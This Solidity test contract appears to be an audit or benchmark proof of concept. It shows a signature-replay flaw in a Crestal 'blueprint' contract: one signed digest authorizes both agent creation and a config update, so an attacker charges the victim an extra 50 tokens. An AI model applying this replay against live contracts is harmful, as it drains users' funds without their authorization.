// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L06_r1 is ExhibitHarness {
    address victim;
    uint256 pk = 0xA11CE;
    string proposal = "ipfs://QmProposalBase64";
    string serverURL = "app.crestal.network"; // matches hardcoded URL in updateWorkerDeploymentConfigWithSig
    bytes32 projId = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);

    function _setup() private {
        victim = vm.addr(pk);
        _victim(victim);
        _attacker(address(0xBAD));
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 1000e18);
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();

        // Victim signs a deployment digest intending to create ONE agent (cost 100e18)
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);

        // Attacker relays the signature for the intended agent creation (charges 100e18)
        vm.startPrank(address(0xBAD));
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projId, proposal, workerAddress, serverURL, address(mockToken), sig
        );

        // Attacker replays the SAME signature into updateWorkerDeploymentConfigWithSig:
        // its digest = DeploymentRequest(projectId, updatedBase64Config, "app.crestal.network")
        // which is byte-identical to the digest the victim signed for agent creation.
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, requestID, proposal, sig
        );
        vm.stopPrank();

        uint256 balAfter = mockToken.balanceOf(victim);
        // Victim authorized only 100e18; signature confusion drains an extra 50e18
        assertEq(balBefore - balAfter, 150e18, "expected unauthorized extra update charge");
        assertTrue(balBefore - balAfter > 100e18, "replay did not drain extra funds");
    }
}
